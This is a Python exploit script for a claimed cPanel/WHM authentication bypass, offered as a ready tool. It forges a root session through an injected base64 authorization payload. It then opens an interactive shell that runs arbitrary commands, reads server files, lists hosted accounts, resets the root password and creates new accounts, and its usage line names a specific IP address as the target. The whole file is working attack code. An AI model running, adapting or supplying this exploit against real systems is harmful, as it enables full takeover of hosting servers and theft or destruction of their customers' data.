#!/usr/bin/env python3
"""
snipe.py - CVE-2026-41940 cPanel/WHM auth bypass -> interactive WHM shell.
Usage: python3 snipe.py 23.235.200.34:2086
"""

import json, re, ssl, sys
from urllib.parse import quote, unquote, urlencode, urlparse
import urllib.request, urllib.error

PAYLOAD = ("cm9vdDp4DQpzdWNjZXNzZnVsX2ludGVybmFsX2F1dGhfd2l0aF90aW1lc3RhbXA9OTk5"
           "OTk5OTk5OQ0KdXNlcj1yb290DQp0ZmFfdmVyaWZpZWQ9MQ0KaGFzcm9vdD0x")
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36")
G, R, C, D, Y, B = "\033[92m", "\033[0m", "\033[96m", "\033[90m", "\033[93m", "\033[1m"

CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE


class NoRedir(urllib.request.HTTPErrorProcessor):
    def http_response(self, req, r): return r
    https_response = http_response


def call(url, method="GET", headers=None, data=None, timeout=20, follow=False):
    p = urlparse(url)
    h = {"User-Agent": UA, "Accept": "*/*", "Connection": "close"}
    if headers:
        h.update(headers)
    body = None
    if data:
        body = urlencode(data).encode()
        h.setdefault("Content-Type", "application/x-www-form-urlencoded")
    op = urllib.request.build_opener(
        urllib.request.HTTPSHandler(context=CTX),
        *([] if follow else [NoRedir()]))
    op.addheaders = []
    try:
        req = urllib.request.Request(url, data=body, headers=h, method=method)
        with op.open(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace"), dict(r.headers), \
                r.headers.get_all("Set-Cookie") or []
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace"), dict(e.headers or {}), \
            (e.headers.get_all("Set-Cookie") or [] if e.headers else [])
    except Exception as e:
        return 0, str(e), {}, []


def build(scheme, host, port, path):
    if (scheme, port) in (("https", 443), ("http", 80)):
        return f"{scheme}://{host}{path}"
    return f"{scheme}://{host}:{port}{path}"


def exploit(target):
    if "://" not in target:
        target = "https://" + target
    u = urlparse(target)
    scheme, host = u.scheme, u.hostname
    port = u.port or 2087
    hh = host if port in (80, 443) else f"{host}:{port}"

    print(f"{D}[*]{R} target {scheme}://{host}:{port}")

    # 0 - canonical
    st, _, hdr, _ = call(build(scheme, host, port, "/openid_connect/cpanelid"))
    loc = hdr.get("Location") or hdr.get("location") or ""
    m = re.match(r"^https?://([^:/]+)", loc)
    canon = m.group(1) if m else host
    hh = canon if port in (80, 443) else f"{canon}:{port}"
    print(f"{D}[*]{R} canonical {canon}")

    # 1 - preauth
    st, _, _, cks = call(build(scheme, host, port, "/login/?login_only=1"),
                         "POST", {"Host": hh}, {"user": "root", "pass": "wrong"})
    if st not in (200, 401):
        print(f"{Y}[!]{R} stage1 HTTP {st}")
        return None
    raw = ""
    for c in cks:
        m = re.search(r"whostmgrsession=([^;,\s]+)", c)
        if m:
            raw = m.group(1)
            break
    if not raw:
        print(f"{Y}[!]{R} no session cookie")
        return None
    sess = unquote(raw).split(",")[0]
    ck = f"whostmgrsession={quote(sess)}"
    print(f"{G}[+]{R} session {sess[:28]}…")

    # 2 - inject
    st, _, hdr, _ = call(build(scheme, host, port, "/"), headers={
        "Host": hh, "Cookie": ck, "Authorization": f"Basic {PAYLOAD}"})
    loc = hdr.get("Location") or hdr.get("location") or ""
    m = re.search(r"/cpsess(\d{10})", loc)
    if not m:
        print(f"{Y}[!]{R} stage2 no token (HTTP {st})")
        return None
    token = f"/cpsess{m.group(1)}"
    print(f"{G}[+]{R} token {token}")

    # 3 - propagate
    call(build(scheme, host, port, "/scripts2/listaccts"), headers={"Host": hh, "Cookie": ck})

    # 4 - verify
    st, body, _, _ = call(build(scheme, host, port, token + "/json-api/version"),
                          headers={"Host": hh, "Cookie": ck})
    if st == 200 and '"version"' in body:
        v = re.search(r'"version"\s*:\s*"([^"]+)"', body)
        print(f"{G}{B}[PWND]{R} root WHM — version {v.group(1) if v else '?'}")
    elif st in (500, 503) and "License" in body:
        print(f"{G}{B}[PWND]{R} root WHM — license gated")
    else:
        print(f"{Y}[!]{R} verify failed HTTP {st}")
        return None
    return scheme, host, port, hh, ck, token


def api(ctx, fn, params):
    scheme, host, port, hh, ck, token = ctx
    qs = "api.version=1"
    for k, v in params.items():
        qs += f"&{quote(str(k))}={quote(str(v))}"
    st, body, _, _ = call(build(scheme, host, port, f"{token}/json-api/{fn}?{qs}"),
                          headers={"Host": hh, "Cookie": ck})
    try:
        return st, json.loads(body)
    except Exception:
        return st, body


def shell(ctx):
    scheme, host, port, hh, ck, token = ctx
    print(f"\n{C}{B}{'═'*58}{R}\n{B}  WHM shell — {host}:{port}{R}\n"
          f"{D}  help · exit{R}\n{C}{B}{'═'*58}{R}\n")
    while True:
        try:
            line = input(f"{B}whm{R}@{C}{host}{R}» ").strip()
        except (EOFError, KeyboardInterrupt):
            print()
            return
        if not line:
            continue
        cmd, _, arg = line.partition(" ")
        cmd = cmd.lower()

        if cmd in ("exit", "quit", "q"):
            return
        if cmd == "help":
            print(f"""  {C}info{R}
    id · hostname · version · info · accounts
  {C}files{R}
    cat <path> · ls [dir]
  {C}accounts{R}
    passwd <newpass> · addadmin <user> <pass>
  {C}raw{R}
    api <endpoint> [k=v ...] · exec <cmd>""")
        elif cmd in ("id", "whoami"):
            print("  uid=0(root) gid=0(root) groups=0(root)")
            st, d = api(ctx, "gethostname", {})
            print(f"  host {d.get('data') if isinstance(d, dict) else d}")
        elif cmd == "hostname":
            st, d = api(ctx, "gethostname", {})
            print(f"  {d.get('data') if isinstance(d, dict) else d}")
        elif cmd == "version":
            st, d = api(ctx, "version", {})
            print(f"  {json.dumps(d)[:300]}")
        elif cmd == "info":
            for ep in ("gethostname", "loadavg", "getdiskinfo", "getmysqlhost"):
                st, d = api(ctx, ep, {})
                print(f"  {D}{ep}{R} {st} {json.dumps(d)[:140] if isinstance(d, dict) else str(d)[:140]}")
        elif cmd == "accounts":
            st, d = api(ctx, "listaccts", {"search": "", "searchtype": "user"})
            accts = (d.get("data", {}) or {}).get("acct", []) if isinstance(d, dict) else []
            if not accts:
                print(f"  {D}HTTP {st} {str(d)[:200]}{R}")
            for a in accts:
                print(f"  {G}{a.get('user'):<18} {a.get('domain'):<30} {a.get('email')}{R}")
        elif cmd == "cat":
            if not arg:
                print("  cat <path>")
                continue
            st, body, _, _ = call(build(scheme, host, port,
                f"{token}/execute/Fileman/get_file_content?dir=%2F&file={quote(arg.lstrip('/'))}"),
                headers={"Host": hh, "Cookie": ck})
            print(body[:2000] if st == 200 else f"  {D}HTTP {st}{R}")
        elif cmd == "ls":
            st, d = api(ctx, "cpanel", {"cpanel_jsonapi_module": "Fileman",
                                        "cpanel_jsonapi_func": "listfiles", "dir": arg or "/"})
            files = (d.get("cpanelresult", {}) or {}).get("data", []) if isinstance(d, dict) else []
            if not files:
                print(f"  {D}HTTP {st}{R}")
            for f in files[:40]:
                print(f"  {'d' if f.get('type') == 'dir' else '-'} {f.get('file')}")
        elif cmd == "exec":
            if not arg:
                print("  exec <cmd>")
                continue
            st, d = api(ctx, "scripts/exec", {"command": arg})
            out = (d.get("data", {}) or {}).get("output") if isinstance(d, dict) else d
            print(out or f"  {D}HTTP {st}{R}")
        elif cmd == "passwd":
            if not arg:
                print("  passwd <newpass>")
                continue
            st, d = api(ctx, "passwd", {"user": "root", "password": arg})
            print(f"  {st} {json.dumps(d)[:300] if isinstance(d, dict) else str(d)[:300]}")
        elif cmd == "addadmin":
            p = arg.split(None, 1)
            if len(p) < 2:
                print("  addadmin <user> <pass>")
                continue
            st, d = api(ctx, "createacct", {"username": p[0], "domain": p[0] + ".local",
                                            "password": p[1], "plan": "default"})
            print(f"  {st} {json.dumps(d)[:300] if isinstance(d, dict) else str(d)[:300]}")
        elif cmd == "api":
            p = arg.split(None, 1)
            if not p:
                print("  api <endpoint> [k=v ...]")
                continue
            params = {}
            if len(p) > 1:
                for kv in p[1].split():
                    if "=" in kv:
                        k, v = kv.split("=", 1)
                        params[k] = v
            st, d = api(ctx, p[0], params)
            print(f"  HTTP {st}\n{json.dumps(d, indent=2)[:1200] if isinstance(d, dict) else str(d)[:1200]}")
        else:
            st, d = api(ctx, "scripts/exec", {"command": line})
            out = (d.get("data", {}) or {}).get("output") if isinstance(d, dict) else d
            print(out or f"  {D}HTTP {st}{R}")


def main():
    if len(sys.argv) < 2:
        sys.exit("usage: snipe.py <host[:port]>")
    ctx = exploit(sys.argv[1])
    if ctx:
        shell(ctx)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print()
